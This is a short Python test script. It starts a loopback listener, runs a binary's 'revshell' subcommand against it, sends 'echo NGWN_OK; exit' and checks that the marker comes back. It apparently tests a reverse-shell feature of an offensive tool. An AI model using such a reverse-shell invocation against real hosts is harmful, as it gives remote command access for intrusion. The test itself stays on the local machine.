#!/usr/bin/env python3
import os
import socket
import subprocess
import sys
import threading
import time

binary = sys.argv[1]
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("127.0.0.1", 0))
srv.listen(1)
port = srv.getsockname()[1]
received = []
done = threading.Event()


def server():
    conn, _ = srv.accept()
    conn.settimeout(5)
    conn.sendall(b"echo NGWN_OK; exit\n")
    while True:
        try:
            data = conn.recv(4096)
        except socket.timeout:
            break
        if not data:
            break
        received.append(data)
    conn.close()
    srv.close()
    done.set()


t = threading.Thread(target=server, daemon=True)
t.start()
p = subprocess.run([binary, "revshell", "--lhost", "127.0.0.1", "--lport", str(port)],
                   timeout=10)
if p.returncode != 0:
    print("revshell returned", p.returncode)
    sys.exit(1)
if not done.wait(5):
    print("listener did not finish")
    sys.exit(1)
out = b"".join(received)
if b"NGWN_OK" not in out:
    print("unexpected revshell output:", out)
    sys.exit(1)
print("revshell OK")
